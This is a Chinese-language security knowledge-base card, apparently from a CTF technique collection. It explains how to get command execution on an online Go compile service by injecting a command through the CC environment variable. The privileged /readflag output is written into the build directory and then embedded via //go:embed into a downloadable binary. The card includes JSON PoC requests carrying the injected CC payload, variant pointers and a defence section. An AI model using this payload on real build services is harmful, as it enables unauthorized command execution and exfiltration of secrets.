---
id: web-golang-build-cc-inject-go-embed-offline-flag-exfil
title: Go 编译服务无出网外带：CC 注入把 /readflag 输出写入构建目录，再用 go:embed 编入二进制下载
type: scenario
domain: web
path: web/golang
technique: go-build-cc-inject-go-embed-exfil
tags:
- go
- golang
- cgo
- build-service
- cc-injection
- go-embed
- exfiltration
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-12'
verification:
  verified_by: V1076
  verified_at: '2026-12-12T13:58:54+08:00'
  notes: 已对照原文全文与4张图片核对；go env含CC=gcc与CGO_ENABLED=1、文档CC定义、POST /build请求env含GOOS/GOARCH/CGO_ENABLED/CC反连与import C代码、反弹shell成功且ls见/flag与/readflag，均与原文一致；卡片聚焦原文不出网变体（CC写入/tmp/build/flag.txt后//go:embed编入二进制下载，服务仅清理main.go与main两文件故flag.txt可跨构建保留），与既有CC注入卡为related（收尾与外带通道不同）；无出网变体作关联不单卡的理由成立；原文未标注组件版本，未填affected_versions
url: /docs/web/golang/web-golang-build-cc-inject-go-embed-offline-flag-exfil/
draft: false
kb_aliases:
- Go build CC 注入无回显外带
- go:embed 带出 flag
- 编译期 embed 外带
- 不出网 RCE 回显
- readflag 输出嵌入二进制
---

## 一句话结论

当在线 Go 编译服务允许用户覆盖 `CC`、但构建机不出网且只能下载编译产物时，可以先用 `CC='bash -c "/readflag > /tmp/build/flag.txt"'` 借 cgo 构建执行特权程序、把输出写进构建目录（`go:embed` 只能嵌入模块目录内的文件），再提交带 `//go:embed flag.txt` 的源码编译出内嵌秘密的二进制，下载后 `strings` 或运行即得 flag。

## 原理

- **CC 是构建期命令注入点**：`go build` 在 `CGO_ENABLED=1` 且源码 `import "C"` 时会调用 `CC` 指定的 C 编译器命令，值来自请求可控的 `env`，等于任意命令执行（见既有 CC 注入卡）。
- **不出网/无回显时的困境**：反弹 shell 需要构建机出网，错误回显需要服务把 stderr 回传；两者都被否时，必须把命令输出落到某个“可被取回”的位置——而服务唯一稳定回传的是编译产物。
- **go:embed 的目录边界**：`//go:embed` 只能嵌入源文件所在模块目录内的文件，不能用 `../` 引用模块外路径。因此不能直接 embed `/flag`，也不能让 embed 去执行 `/readflag`；必须先在构建期把内容写到模块目录（构建工作目录）里。
- **两阶段组合**：第一阶段用 `CC` 在构建时执行 `/readflag > /tmp/build/flag.txt`，该目录正是服务写入 `main.go` 并执行 `go build` 的工作目录；第二阶段提交普通程序（不需要 cgo、不需要交叉编译），用 `//go:embed flag.txt` 把刚写下的内容编进二进制；服务把二进制返回给请求方，本地 `strings main | grep flag` 或运行即可读出。
- **为什么第一阶段的写入能保留到第二阶段**：服务每次构建都在同一路径 `/tmp/build/` 下写 `main.go`，只清理 `main.go` 与 `main` 两个文件，`flag.txt` 作为旁路文件留在目录中，供下一次构建嵌入。

## 触发条件

- 在线 Go 编译接口允许控制构建环境变量（至少 `CC` 与 `CGO_ENABLED`），构建机可执行特权 helper（如 SUID 的 `/readflag`）或命令输出需要经文件回传。
- 构建机不出网或无法监听端口，无法反弹/外带。
- 编译产物会返回给请求方（下载二进制）。
- Go 版本 ≥ 1.16（`go:embed` 可用）；构建目录在两次构建之间不被整体清空。

## 利用步骤

1. 确认构建环境：`go env` 可见 `CC`、`CGO_ENABLED`，并确认 Go 版本支持 embed。
2. 第一阶段提交带 `import "C"` 的源码，`env` 设 `CGO_ENABLED=1`、`CC='bash -c "/readflag > /tmp/build/flag.txt"'`，触发构建；构建失败也无妨，关键是命令已执行。
3. 第二阶段提交 `//go:embed flag.txt` 的源码（无需 cgo），构建成功后下载二进制。
4. 本地执行 `strings main | grep flag` 或直接运行二进制，读出被嵌入的秘密。
5. 若 flag 文件本身可读，可跳过第一阶段，直接用 cgo polyglot `#include` 把文件编进二进制。

## PoC

```json
// 阶段 1：把特权程序输出写进构建目录
{
  "env": {
    "CGO_ENABLED": "1",
    "CC": "bash -c \"/readflag > /tmp/build/flag.txt\""
  },
  "code": "package main\nimport \"C\"\nfunc main(){}"
}
```

```json
// 阶段 2：把构建目录里的 flag.txt 编进二进制
{
  "env": {},
  "code": "package main\nimport (\n  _ \"embed\"\n  \"fmt\"\n)\n//go:embed flag.txt\nvar s string\nfunc main(){ fmt.Println(s) }"
}
```

```bash
strings main | grep -i flag
```

## 变体与关联

- 同一起点、不同收尾：反弹 shell（出网）与 stderr 回显（`CC` 后接 `>&2; false`）见 `web-golang-build-env-cc-injection-command-exec`。
- 不经过 CC、直接读构建机可读文件并编进二进制：cgo polyglot `#include`/`.incbin`，见 `web-golang-cgo-polyglot-compile-time-file-read`。
- 同类“构建产物即信息通道”的思路可迁移到其他在线编译服务（Rust/Java 等）：编译期把秘密写进产物目录，再触发一次编译把文件带入可下载产物。

## 检测与防御

- 构建环境变量白名单，禁止用户设置 `CC`/`CXX`/`CGO_ENABLED` 之外的构建开关；或固定 `CGO_ENABLED=0`。
- 构建容器不放置 SUID helper 与任何秘密文件，构建用户无特权；构建目录按会话隔离并在每次构建前清空，防止跨构建残留文件被 embed。
- 对返回给用户的编译产物做检查（异常体积、可疑嵌入内容）；监控构建过程中派生的 shell/子进程。
- 纵深防御：即使 RCE 成立，无秘密、无出网的构建沙箱也使两阶段外带无目标可读。
